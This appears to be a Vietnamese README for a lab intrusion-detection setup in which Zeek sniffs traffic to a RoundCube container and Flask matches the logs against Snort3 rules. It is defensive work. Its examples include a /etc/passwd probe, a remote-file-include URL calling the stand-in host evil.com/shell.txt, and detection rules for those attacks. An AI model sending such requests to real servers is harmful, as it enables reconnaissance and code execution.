# Tổng quan hệ thống giám sát mạng và phát hiện tấn công

## Kiến trúc tổng thể

Hệ thống gồm 3 thành phần chính chạy trên Docker:

```
┌─────────────────────────────────────────────────────────────────┐
│                      Docker Environment                         │
│                                                                 │
│  ┌──────────────┐    shared network    ┌─────────────────────┐  │
│  │  RoundCube   │◄════════════════════►│   Zeek Container    │  │
│  │  Web Server  │    namespace         │   (zeek-monitor)    │  │
│  │  (port 80)   │                      │                     │  │
│  └──────┬───────┘                      │  - Bắt gói tin      │  │
│         │                              │  - Phân tích HTTP    │  │
│         │ port 81                      │  - Ghi log TSV       │  │
│         │                              └──────────┬──────────┘  │
│         │                                         │              │
│         │                              volume: ./logs            │
│         │                                         │              │
│         │                              ┌──────────▼──────────┐  │
│         │                              │   Web UI Container  │  │
│         │                              │   (zeek-web-ui)     │  │
│         │                              │   Flask + Snort3    │  │
│         │                              │   Rules Engine      │  │
│         │                              │   (port 82)         │  │
│         │                              └─────────────────────┘  │
└─────────┼────────────────────────────────────────────────────────┘
          │
    ┌─────▼─────┐
    │  Browser  │──── localhost:81 → RoundCube (tạo traffic)
    │           │──── localhost:82 → Dashboard  (xem kết quả)
    └───────────┘
```

---

## Quy trình xử lý từ đầu đến cuối

### Bước 1: Bắt gói tin mạng (Packet Capture)

**File:** `docker-compose.yml` + `Dockerfile`

Zeek container chia sẻ network namespace với RoundCube container thông qua:

```yaml
network_mode: "container:roundcube_143-web-1"
```

Điều này cho phép Zeek "nhìn thấy" toàn bộ traffic đi vào/ra RoundCube trên interface `eth0`, giống như đặt một thiết bị nghe lén (sniffer) ngay bên trong server.

Zeek được chạy ở chế độ live capture với flag `-C` (bỏ qua checksum):

```bash
zeek -C -i eth0 /opt/zeek/scripts/monitor.zeek
```

Các quyền cần thiết để bắt gói tin raw:
- `NET_RAW` - cho phép tạo raw socket
- `NET_ADMIN` - cho phép cấu hình network interface

---

### Bước 2: Phân tích giao thức (Protocol Analysis)

**File:** `scripts/monitor.zeek`

Zeek tự động phân tích traffic thành các giao thức cụ thể nhờ các module built-in:

```zeek
@load base/protocols/http    # Phân tích HTTP request/response
@load base/protocols/conn    # Theo dõi kết nối TCP/UDP
@load base/protocols/dns     # Phân tích DNS queries
@load base/protocols/smtp    # Phân tích email SMTP
@load base/protocols/ssl     # Phân tích SSL/TLS handshake
```

Zeek không chỉ bắt raw packet mà còn **tái cấu trúc (reassemble)** toàn bộ phiên kết nối, hiểu được từng trường trong giao thức HTTP như method, URI, headers, response code.

---

### Bước 3: Ghi log chi tiết (Logging)

**File:** `scripts/monitor.zeek`

Zeek tạo ra nhiều file log định dạng TSV (Tab-Separated Values):

| File log | Nội dung | Ví dụ |
|----------|----------|-------|
| `http.log` | Mọi HTTP request/response | GET /webmail/, POST /login |
| `conn.log` | Mọi kết nối TCP/UDP | IP nguồn, đích, duration, bytes |
| `http_post_body.log` | Nội dung POST body (custom) | username=admin&password=... |
| `dns.log` | DNS queries | Tên miền được truy vấn |
| `ssl.log` | SSL/TLS connections | Certificate info |
| `files.log` | File được truyền qua mạng | Upload/download |

#### Custom log: HTTP POST Body

Đây là module tự viết (`HTTPPostBody`) vì Zeek mặc định **không ghi nội dung POST body**:

```
Quy trình capture POST body:

  http_request() ──► Phát hiện POST/PUT/PATCH
        │                     │
        ▼                     ▼
  http_header()     Tạo record Info{} lưu tạm
        │             vào table post_data[]
        ▼
  http_entity_data() ──► Nối body data (tối đa 4KB)
        │
        ▼
  http_end_entity() ──► Ghi log + xóa khỏi bộ nhớ tạm
```

Các event Zeek được sử dụng theo thứ tự:
1. `http_request` - Khi nhận được HTTP request, kiểm tra method
2. `http_header` - Bắt Content-Type và Host header
3. `http_entity_data` - Đọc từng chunk body data, nối lại (giới hạn 4KB)
4. `http_end_entity` - Request kết thúc, ghi vào file `http_post_body.log`

---

### Bước 4: Đọc và parse log (Log Parsing)

**File:** `web/app.py` - Hàm `parse_zeek_log()`

Flask backend đọc các file log TSV từ thư mục `/opt/zeek/logs/` (mount volume từ Zeek container).

```
Zeek log format (TSV):
#separator \x09
#fields ts  uid  id.orig_h  id.orig_p  id.resp_h  ...
1770899123.456  C1abc2  172.19.0.1  45678  172.19.0.4  80  GET  /login  ...
```

Quá trình parse:
1. Đọc dòng `#fields` để lấy tên các cột
2. Mỗi dòng data được split theo TAB
3. Trường `ts` (Unix timestamp) được convert thành datetime đọc được
4. Kết quả: list of dict `[{"ts": "2026-02-12 21:30:00", "method": "GET", "uri": "/login", ...}]`

---

### Bước 5: So khớp Snort3 Rules (Rule Matching)

**File:** `web/app.py` - Class `SnortRuleEngine`

Đây là bước quan trọng nhất: so khớp dữ liệu từ Zeek log với bộ 4000+ Snort3 community rules để phát hiện tấn công.

#### 5.1 Parse Snort Rules

File `snort3-community.rules` chứa ~4017 rules. Mỗi rule có format:

```
alert tcp $EXTERNAL_NET any -> $HTTP_SERVERS $HTTP_PORTS (
    msg:"SERVER-WEBAPP /etc/passwd file access attempt";
    content:"/etc/passwd",fast_pattern,nocase;
    service:http;
    classtype:attempted-recon;
    sid:1122; rev:16;
)
```

Trích xuất từ mỗi rule:
- `msg` - Tên/mô tả cuộc tấn công
- `content:"..."` - Chuỗi pattern cần tìm (có thể chứa hex `|XX XX|`)
- `pcre:"/regex/"` - Regular expression bổ sung
- `sid` - Snort Rule ID (định danh duy nhất)
- `classtype` - Phân loại tấn công
- `service:http` - Loại dịch vụ áp dụng
- Modifiers: `nocase`, `http_uri`, `http_client_body`, `http_header`

#### 5.2 Lọc rules liên quan HTTP

Từ ~4017 rules, lọc ra ~2318 rules liên quan HTTP dựa trên:
- `service:http` hoặc `$HTTP_PORTS` trong header
- Có modifier `http_uri`, `http_client_body`, `http_header`
- classtype là `web-application-attack` hoặc `web-application-activity`
- msg chứa từ khóa: sql, xss, traversal, webapp, http, web

#### 5.3 So khớp (Matching)

Với mỗi dòng trong Zeek log, so khớp lần lượt qua tất cả HTTP rules:

```
Quy trình matching mỗi HTTP request:

  Zeek http.log row
  ┌─────────────────────────────────┐
  │ uri: /index.php?path=http://... │
  │ host: localhost                 │
  │ method: GET                     │
  │ user_agent: curl/8.0            │
  └───────────────┬─────────────────┘
                  │
                  ▼
  ┌───────────────────────────────────┐
  │ Với mỗi rule trong 2318 HTTP rules│
  │                                   │
  │  1. Check content patterns:       │
  │     - http_uri → chỉ so URI       │
  │     - http_client_body → so body  │
  │     - http_header → so headers    │
  │     - generic → so tất cả fields  │
  │     - nocase → không phân biệt    │
  │       chữ hoa/thường              │
  │                                   │
  │  2. Check PCRE regex:             │
  │     - Áp dụng regex lên URI+body  │
  │     - Hỗ trợ flags: i, m, s      │
  │                                   │
  │  3. TẤT CẢ content + pcre phải   │
  │     match → rule matched          │
  └───────────────┬───────────────────┘
                  │
                  ▼
           Match? ──► Tạo Alert
```

Matching logic cho `http.log`:
- Lấy: URI, host, method, user_agent, IP nguồn, timestamp
- URL decode URI để phát hiện encoding bypass (%2F → /)
- So lần lượt qua rules, dừng khi match rule đầu tiên (tránh spam)

Matching logic cho `http_post_body.log`:
- Thêm: POST body content
- URL decode cả body
- Cho phép rules với `http_client_body` modifier match vào nội dung POST

---

### Bước 6: Phân loại mức độ nghiêm trọng (Severity Classification)

Mỗi rule có `classtype` được map sang severity:

| Severity | Classtype | Ý nghĩa |
|----------|-----------|----------|
| **HIGH (1)** | web-application-attack | Tấn công web app (SQLi, XSS, RFI) |
| **HIGH (1)** | attempted-admin | Cố truy cập admin |
| **HIGH (1)** | trojan-activity | Hoạt động trojan/malware |
| **HIGH (1)** | shellcode-detect | Phát hiện shellcode |
| **HIGH (1)** | denial-of-service | Tấn công DoS |
| **MEDIUM (2)** | attempted-recon | Dò quét thông tin |
| **MEDIUM (2)** | suspicious-login | Đăng nhập đáng ngờ |
| **MEDIUM (2)** | attempted-dos | Cố tấn công DoS |
| **MEDIUM (2)** | policy-violation | Vi phạm chính sách |
| **LOW (3)** | misc-activity | Hoạt động khác |
| **LOW (3)** | protocol-command-decode | Decode lệnh giao thức |

---

### Bước 7: Hiển thị trên Dashboard (Visualization)

**File:** `web/templates/index.html`

Dashboard web tại `localhost:82` hiển thị kết quả phân tích.

#### Trang Overview
- **Stats cards**: HTTP Requests, Connections, POST with Body, IDS Alerts, High Severity, Snort Rules loaded, HTTP Rules Active
- **Chart HTTP Methods**: Phân bố GET/POST/PUT/DELETE
- **Chart Status Codes**: Phân bố 200/301/302/404/500
- **Chart Alerts by Category**: Phân bố theo classtype
- **Top URIs / Top IPs**: Bảng xếp hạng truy cập

#### Trang IDS Alerts
- **Rule info bar**: Tổng rules, HTTP rules, severity breakdown
- **Filter**: Theo severity (HIGH/MEDIUM/LOW) và search text
- **Alert cards**: Mỗi alert hiển thị:
  - Badge severity (đỏ=HIGH, vàng=MEDIUM, cyan=LOW)
  - SID:rev (mã rule Snort)
  - Rule message (mô tả tấn công)
  - Classtype tag
  - Chi tiết request (method + URI + body)
  - IP nguồn và timestamp

#### Trang Log Viewer
- Xem raw log files từ Zeek
- Bảng dữ liệu có thể tìm kiếm

---

## Ví dụ luồng phát hiện tấn công

### Kịch bản: Attacker thử truy cập /etc/passwd

```
1. Attacker gửi request:
   curl http://localhost:81/etc/passwd

2. Traffic đi vào Docker → RoundCube container (port 80)

3. Zeek bắt packet trên eth0 (cùng network namespace)
   → Event http_request() triggered
   → Ghi vào http.log:
     ts=1770907612  method=GET  uri=/etc/passwd  id.orig_h=172.19.0.1

4. Flask backend đọc http.log
   → parse_zeek_log() trả về rows

5. SnortRuleEngine.match_http_log() chạy:
   → uri = "/etc/passwd"
   → Duyệt qua 2318 HTTP rules
   → Rule SID:1122 match:
     - content:"/etc/passwd" ← có trong URI ✓
     - nocase ← không phân biệt hoa/thường ✓

6. Tạo Alert:
   {
     sid: 1122,
     msg: "SERVER-WEBAPP /etc/passwd file access attempt",
     classtype: "attempted-recon",
     severity: 2 (MEDIUM),
     ip: "172.19.0.1",
     detail: "GET /etc/passwd"
   }

7. Dashboard hiển thị alert với badge MEDIUM màu vàng
```

### Kịch bản: PHP Remote File Include

```
1. Request: GET /index.php?path=http://evil.com/shell.txt

2. Zeek ghi log: uri=/index.php?path=http://evil.com/shell.txt

3. Rule SID:2002 match:
   - content:".php" ← có trong URI ✓
   - content:"path=" ← có trong URI ✓
   - pcre:"/path=(https?|ftps?|php)/i" ← regex match ✓

4. Alert: "SERVER-WEBAPP remote include path attempt"
   Severity: HIGH (web-application-attack)
```

---

## Cấu trúc file dự án

```
Zeek/
├── docker-compose.yml          # Orchestration 2 containers
├── Dockerfile                  # Zeek container (zeek/zeek:latest + tcpdump)
├── snort3-community.rules      # 4017 Snort3 IDS rules
├── scripts/
│   └── monitor.zeek            # Zeek script: capture + log HTTP traffic
├── web/
│   ├── Dockerfile              # Python 3.12 slim
│   ├── requirements.txt        # Flask
│   ├── app.py                  # Backend: parse logs + Snort rule engine
│   └── templates/
│       └── index.html          # Dashboard UI
├── logs/                       # Zeek output (volume mount)
│   ├── http.log                # HTTP requests/responses
│   ├── conn.log                # All connections
│   ├── http_post_body.log      # POST body content (custom)
│   ├── dns.log                 # DNS queries
│   ├── ssl.log                 # SSL/TLS info
│   ├── files.log               # File transfers
│   └── ...
└── test_snort_rules.sh         # Test cases kiểm tra phát hiện tấn công
```

---

## Tóm tắt pipeline

```
Network Traffic
      │
      ▼
┌─────────────┐    raw packets     ┌──────────────┐
│  RoundCube  │ ◄════════════════► │     Zeek     │
│  (target)   │    shared network  │  (sniffer)   │
└─────────────┘                    └──────┬───────┘
                                          │
                                   Protocol Analysis
                                   + Log Generation
                                          │
                                   ┌──────▼───────┐
                                   │  Log Files   │
                                   │  (TSV format) │
                                   └──────┬───────┘
                                          │
                                   ┌──────▼───────┐
                                   │  Flask App   │
                                   │              │
                                   │ 1. Parse logs │
                                   │ 2. Match rules│
                                   │ 3. Gen alerts │
                                   └──────┬───────┘
                                          │
                                   ┌──────▼───────┐
                                   │  Dashboard   │
                                   │  (Web UI)    │
                                   │              │
                                   │ Stats/Charts │
                                   │ IDS Alerts   │
                                   │ Log Viewer   │
                                   └──────────────┘
```

**Zeek** chịu trách nhiệm bắt gói tin và phân tích giao thức → ghi log cấu trúc.
**Snort3 Rules** cung cấp bộ chữ ký (signatures) phát hiện tấn công đã biết.
**Flask backend** kết nối hai thành phần: đọc log từ Zeek, so khớp với Snort rules, tạo alerts.
**Web Dashboard** hiển thị kết quả trực quan cho người quản trị.
